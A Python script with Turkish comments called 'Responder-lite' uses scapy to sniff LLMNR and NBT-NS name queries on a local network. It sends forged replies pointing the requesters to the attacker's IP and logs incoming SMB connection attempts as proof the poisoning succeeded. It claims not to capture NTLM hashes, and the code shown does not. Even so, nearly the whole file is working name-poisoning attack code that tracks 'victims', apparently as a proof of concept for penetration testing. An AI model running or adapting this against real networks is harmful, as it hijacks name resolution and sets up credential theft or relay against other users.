"""
Responder-lite: LLMNR/NBT-NS spoof reply + SMB SYN gozlem.
NTLM hash ALINMAZ, sadece saldirinin sonuna kadar vardigini ispat eder.

Protokol:
  1. UDP 5355 LLMNR query gorursek -> spoof cevap yolla (ben o host'um de)
  2. UDP 137 NBT-NS query gorursek  -> spoof cevap yolla
  3. TCP 445 SYN gelirse -> "SMB bağlantı denemesi, saldırı çalışti" logla
Hicbir SMB handshake tamamlanmaz, hicbir hash alinmaz.
"""
import time, pathlib, struct, socket, subprocess
from scapy.all import (
    conf, get_if_list, get_if_hwaddr, sniff, sendp, send,
    Ether, IP, UDP, TCP, Raw
)
from scapy.layers.dns import DNS, DNSQR, DNSRR

# ── Configure these for your network ──
MY_IP = "192.168.1.200"
MY_MAC = None  # Set to your adapter MAC, or None for auto-detect
IFACE_INDEX = 20   # Windows interface index (run Get-NetAdapter to find yours)

LOG = pathlib.Path(__file__).with_name("responder_lite.log")

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")

LOG.write_text(f"=== RESPONDER-LITE {time.strftime('%Y-%m-%d %H:%M:%S')} ===\n", encoding="utf-8")
log(f"Spoof IP: {MY_IP}")

r = subprocess.run(["powershell","-NoProfile","-Command",
    f"(Get-NetIPAddress -InterfaceIndex {IFACE_INDEX} -AddressFamily IPv4).IPAddress"],
    capture_output=True, text=True)
if MY_IP not in r.stdout:
    log("Static IP not set, assigning...")
    subprocess.run(["powershell","-NoProfile","-Command",
        f"New-NetIPAddress -InterfaceIndex {IFACE_INDEX} -IPAddress {MY_IP} -PrefixLength 24 -ErrorAction SilentlyContinue"],
        capture_output=True, text=True)
    time.sleep(2)

# Auto-detect MAC if not set
if MY_MAC is None:
    for ifname in get_if_list():
        try:
            m = get_if_hwaddr(ifname)
            if m and "ethernet" in ifname.lower():
                MY_MAC = m.lower().replace("-",":"); break
        except Exception:
            pass
    if MY_MAC is None:
        MY_MAC = get_if_hwaddr(conf.iface).lower().replace("-",":")

target_iface = None
for ifname in get_if_list():
    try:
        if get_if_hwaddr(ifname).lower().replace("-",":") == MY_MAC.lower():
            target_iface = ifname; break
    except Exception:
        pass
if not target_iface:
    target_iface = conf.iface
conf.iface = target_iface
log(f"Interface: {target_iface}")

stats = {
    "llmnr_queries": 0,
    "nbt_queries": 0,
    "llmnr_spoofed": 0,
    "nbt_spoofed": 0,
    "smb_syn_received": 0,
    "poisoned_names": set(),
    "victims": set(),
    "syn_sources": set(),
}

# NBT-NS half-ascii encode/decode
def nbt_decode(enc):
    name = ""
    for j in range(0, len(enc), 2):
        if j+1 < len(enc):
            c = (((enc[j]-ord('A'))<<4) | (enc[j+1]-ord('A'))) & 0xff
            if c == 0x20: break
            name += chr(c) if 0x20 <= c < 127 else '.'
    return name.strip()

def nbt_encode(name):
    name = name[:15].ljust(15, ' ') + '\x00'  # 16 chars, last byte = suffix
    out = b""
    for c in name:
        b = ord(c)
        out += bytes([(b >> 4) + ord('A'), (b & 0xf) + ord('A')])
    return out

def handle_packet(p):
    if not p.haslayer(UDP) and not p.haslayer(TCP):
        return
    if p.haslayer(IP) and p[IP].src == MY_IP:
        return  # kendi paketlerimizi loopback'le gormeyelim

    # TCP 445 SYN -> SMB baglantı denemesi geldi
    if p.haslayer(TCP) and p.haslayer(IP) and p[TCP].dport == 445 and p[IP].dst == MY_IP:
        if (p[TCP].flags & 0x02) and not (p[TCP].flags & 0x10):  # SYN, no ACK
            stats["smb_syn_received"] += 1
            stats["syn_sources"].add(p[IP].src)
            log(f"  🔴 SMB SYN geldi: {p[IP].src}:{p[TCP].sport} -> {MY_IP}:445")
            log(f"     SALDIRI TAM ISLEDI. Responder kurulsaydi bu host SIMDI NTLM hash yollardi.")
        return

    # LLMNR (udp 5355)
    if p.haslayer(UDP) and p[UDP].dport == 5355:
        try:
            raw = bytes(p[UDP].payload)
            # Standart DNS: flags[0]&0x80 == 0 ise query
            if len(raw) < 12: return
            flags = raw[2]
            if flags & 0x80: return  # response
            # Parse qname
            i = 12
            parts = []
            while i < len(raw) and raw[i] != 0:
                ln = raw[i]
                if ln > 63: break
                parts.append(raw[i+1:i+1+ln].decode('ascii','ignore'))
                i += 1 + ln
            if not parts: return
            name = '.'.join(parts)
            stats["llmnr_queries"] += 1
            stats["poisoned_names"].add(f"LLMNR:{name}")
            stats["victims"].add(p[IP].src)

            # Spoof reply: aynı xid, flags=0x8000 (response), 1 answer, type A
            xid = raw[0:2]
            # End of name is at i, qtype/qclass after
            qname_section = raw[12:i+1]  # name + null
            qtype_class   = raw[i+1:i+5]  # type + class
            # Response: header with flags, qd=1, an=1
            resp_header = xid + b'\x80\x00' + b'\x00\x01\x00\x01\x00\x00\x00\x00'
            resp_question = qname_section + qtype_class
            # Answer: name pointer 0xc00c (offset 12), type A, class IN, ttl 30, rdlen 4, rdata
            resp_answer = b'\xc0\x0c' + b'\x00\x01\x00\x01' + b'\x00\x00\x00\x1e' + b'\x00\x04' + socket.inet_aton(MY_IP)
            dns_resp = resp_header + resp_question + resp_answer

            # L2 reply: hedef = query goncgereni
            reply = (
                Ether(src=MY_MAC, dst=p[Ether].src) /
                IP(src=MY_IP, dst=p[IP].src) /
                UDP(sport=5355, dport=p[UDP].sport) /
                Raw(load=dns_resp)
            )
            sendp(reply, iface=target_iface, verbose=0)
            stats["llmnr_spoofed"] += 1
            log(f"  [LLMNR] {p[IP].src} '{name}' sordu -> spoof cevap yollandi")
        except Exception as e:
            log(f"  LLMNR hata: {e}")
        return

    # NBT-NS (udp 137)
    if p.haslayer(UDP) and p[UDP].dport == 137:
        try:
            raw = bytes(p[UDP].payload)
            if len(raw) < 50: return
            flags = raw[2]
            if flags & 0x80: return  # response
            # Query: byte 12 = length of encoded name
            ln = raw[12]
            if ln != 32: return
            enc = raw[13:13+32]
            name = nbt_decode(enc)
            stats["nbt_queries"] += 1
            stats["poisoned_names"].add(f"NBT:{name}")
            stats["victims"].add(p[IP].src)

            # Spoof reply yap
            xid = raw[0:2]
            resp_flags = b'\x85\x00'  # response, auth, recursion+
            counts = b'\x00\x00\x00\x01\x00\x00\x00\x00'  # qd=0, an=1
            # Answer: encoded name, type NB (0x20), class IN, ttl, rdlen=6, flags+ip
            answer_name = bytes([0x20]) + enc + bytes([0x00])
            type_class  = b'\x00\x20\x00\x01'
            ttl = b'\x00\x00\x00\xa5'
            rdata = b'\x00\x06' + b'\x00\x00' + socket.inet_aton(MY_IP)  # rdlen=6, nameflags=0
            dns_resp = xid + resp_flags + counts + answer_name + type_class + ttl + rdata

            reply = (
                Ether(src=MY_MAC, dst=p[Ether].src) /
                IP(src=MY_IP, dst=p[IP].src) /
                UDP(sport=137, dport=p[UDP].sport) /
                Raw(load=dns_resp)
            )
            sendp(reply, iface=target_iface, verbose=0)
            stats["nbt_spoofed"] += 1
            log(f"  [NBT-NS] {p[IP].src} '{name}' sordu -> spoof cevap yollandi")
        except Exception as e:
            log(f"  NBT-NS hata: {e}")
        return

log("")
log("=== 120 sn LLMNR/NBT-NS spoofer + SMB SYN gozlem ===")
log(f"  Herhangi birinin wrong name query'si gelirse biz 'o benim' deriz, IP={MY_IP}")
log("  Sonra o cihaz bizim IP'ye SMB (TCP 445) bağlanmaya kalkarsa SYN gelir -> saldirgan kazanir")
log("")

# filter: LLMNR (UDP 5355), NBT-NS (UDP 137), ve TCP 445 bize gelen
bpf = "(udp port 5355 or udp port 137) or (tcp dst port 445)"
sniff(iface=target_iface, timeout=120, prn=handle_packet,
      filter=bpf, store=False)

log("")
log("=== OZET ===")
log(f"  LLMNR query gorulen: {stats['llmnr_queries']}")
log(f"  LLMNR spoof cevap yollanan: {stats['llmnr_spoofed']}")
log(f"  NBT-NS query gorulen: {stats['nbt_queries']}")
log(f"  NBT-NS spoof cevap yollanan: {stats['nbt_spoofed']}")
log(f"  Benzersiz 'magdur' kaynak IP: {len(stats['victims'])}")
for v in sorted(stats['victims']):
    log(f"    {v}")
log(f"  Poisoned isimler: {len(stats['poisoned_names'])}")
for n in sorted(stats['poisoned_names']):
    log(f"    {n}")
log("")
log(f"  🔴 TCP 445 SYN BİZE GELDİ: {stats['smb_syn_received']}")
if stats['smb_syn_received'] > 0:
    log("  !!!! SALDIRI TAMAMEN CALIISIYOR !!!!")
    log("  Bu SYN'in ardindan gercek Responder/ntlmrelayx NTLM hash alirdi.")
    for s in sorted(stats['syn_sources']):
        log(f"    SYN kaynak: {s}")
else:
    log("  SMB SYN gelmedi. Ya spoof hedefine ulasmadi, ya hedef SMB konusmadi.")

log("")
log(f"=== BITTI === Log: {LOG}")
